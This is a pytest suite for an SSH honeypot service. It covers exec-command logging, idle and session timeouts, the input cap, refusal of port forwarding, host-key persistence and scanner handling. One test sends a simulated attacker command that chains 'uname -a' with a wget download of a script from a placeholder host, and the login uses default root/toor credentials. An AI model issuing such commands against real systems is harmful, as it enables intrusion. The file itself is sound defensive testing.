"""Socket-level tests for the SSH honeypot: exec requests, timeouts, host key."""

import logging
import socket
import time

import paramiko
import pytest

from services.connection_throttle import ConnectionThrottler
from services.protocols import _common
from services.protocols import ssh_honeypot as ssh_mod
from services.protocols.ssh_honeypot import SSHHoneypot, _ServerInterface
from tests._listener import RecordingProcessor, free_port, start, wait_for


@pytest.fixture(autouse=True)
def host_key_dir(tmp_path, monkeypatch):
    monkeypatch.setenv("HONEYOS_DATA_DIR", str(tmp_path))
    monkeypatch.setattr(ssh_mod, "_HOST_KEY", None)
    return tmp_path


@pytest.fixture()
def ssh(app):
    processor = RecordingProcessor()
    throttler = ConnectionThrottler()
    # These tests exercise the shell, not the login policy: let them in.
    hp = SSHHoneypot(port=free_port(), config={"auth_policy": "always"},
                     event_processor=processor, app=app,
                     connection_throttler=throttler)
    start(hp, timeout=30)
    yield hp, processor, throttler
    hp.stop()


def _client(hp) -> paramiko.SSHClient:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect("127.0.0.1", port=hp.port, username="root", password="toor",
                   look_for_keys=False, allow_agent=False, timeout=10,
                   banner_timeout=10, auth_timeout=10)
    return client


def test_exec_command_is_recorded_and_answered(ssh):
    hp, processor, _ = ssh
    client = _client(hp)
    try:
        _, stdout, _ = client.exec_command("uname -a; wget http://x/y.sh", timeout=10)
        out = stdout.read()
        assert stdout.channel.recv_exit_status() == 0
        assert b"command not found" in out
    finally:
        client.close()
    assert wait_for(lambda: processor.of_type("command"))
    event = processor.of_type("command")[-1]
    assert event["details"] == {"command": "uname -a; wget http://x/y.sh", "exec": True}


def test_idle_shell_is_dropped(ssh, monkeypatch):
    hp, _, throttler = ssh
    monkeypatch.setattr(_common, "IDLE_TIMEOUT_SECONDS", 0.5)
    client = _client(hp)
    try:
        chan = client.invoke_shell()
        chan.settimeout(10)
        data = b"x"
        end = time.monotonic() + 10
        while data and time.monotonic() < end:
            data = chan.recv(1024)
        assert data == b""
    finally:
        client.close()
    assert wait_for(lambda: throttler.get_global_active() == 0)


def test_session_deadline_cuts_active_shell(ssh, monkeypatch):
    hp, _, throttler = ssh
    monkeypatch.setattr(_common, "SESSION_MAX_SECONDS", 1.0)
    client = _client(hp)
    try:
        chan = client.invoke_shell()
        chan.settimeout(10)
        end = time.monotonic() + 10
        closed = False
        while time.monotonic() < end:
            try:
                chan.send(b"\r")  # keep it busy so only the deadline applies
                if chan.recv(1024) == b"":
                    closed = True
                    break
            except (OSError, EOFError, paramiko.SSHException):
                closed = True
                break
            time.sleep(0.1)
        assert closed
    finally:
        client.close()
    assert wait_for(lambda: throttler.get_global_active() == 0)


def test_command_buffer_is_capped(ssh):
    hp, processor, _ = ssh
    client = _client(hp)
    try:
        chan = client.invoke_shell()
        chan.settimeout(10)
        chan.send(b"A" * 20000 + b"\r")
        assert wait_for(lambda: processor.of_type("command"), timeout=15)
    finally:
        client.close()
    cmd = processor.of_type("command")[-1]["details"]["command"]
    assert len(cmd) == _common.MAX_LINE_BYTES


def test_port_forwarding_still_refused():
    iface = _ServerInterface(None, None, ("10.0.0.1", 1), None, 22)
    assert iface.check_channel_request("direct-tcpip", 1) == \
        paramiko.OPEN_FAILED_ADMINISTRATIVELY_PROHIBITED


def test_host_key_is_persisted(host_key_dir, monkeypatch):
    key1 = ssh_mod.get_host_key()
    assert (host_key_dir / "ssh_host_rsa_key").exists()
    monkeypatch.setattr(ssh_mod, "_HOST_KEY", None)
    key2 = ssh_mod.get_host_key()
    assert key1.get_fingerprint() == key2.get_fingerprint()


def test_silent_tcp_client_does_not_block_listener(ssh):
    hp, _, _ = ssh
    silent = socket.create_connection(("127.0.0.1", hp.port))
    try:
        client = _client(hp)
        client.close()
    finally:
        silent.close()


def test_scanner_without_banner_is_one_line_and_one_event(ssh, caplog):
    """A port scanner that sends no SSH banner: a connection event, no
    paramiko ERROR traceback in the log."""
    hp, processor, _ = ssh
    caplog.set_level(logging.DEBUG)
    s = socket.create_connection(("127.0.0.1", hp.port), timeout=5)
    s.sendall(b"GET / HTTP/1.0\r\n\r\n")
    s.close()
    assert wait_for(lambda: processor.of_type("connection"), timeout=20)
    event = processor.of_type("connection")[0]
    assert event["details"]["handshake_completed"] is False
    assert event["severity"] == "low"
    time.sleep(0.2)
    errors = [r for r in caplog.records if r.name.startswith("paramiko") and r.levelno >= logging.ERROR]
    assert errors == []
    assert any("SSH handshake failed" in r.getMessage() or "SSH probe" in r.getMessage()
               for r in caplog.records)


def test_paramiko_filter_keeps_other_errors():
    flt = ssh_mod._ParamikoNoiseFilter()
    other = logging.LogRecord("paramiko.transport", logging.ERROR, "", 0, "Unknown exception: x", None, None)
    assert flt.filter(other) and other.levelno == logging.ERROR
    first = logging.LogRecord("paramiko.transport", logging.ERROR, "", 0,
                              "Exception (server): Error reading SSH protocol banner", None, None)
    assert flt.filter(first) and first.levelno == logging.INFO
    tb = logging.LogRecord("paramiko.transport", logging.ERROR, "", 0, "Traceback (most recent call last):", None, None)
    assert not flt.filter(tb)
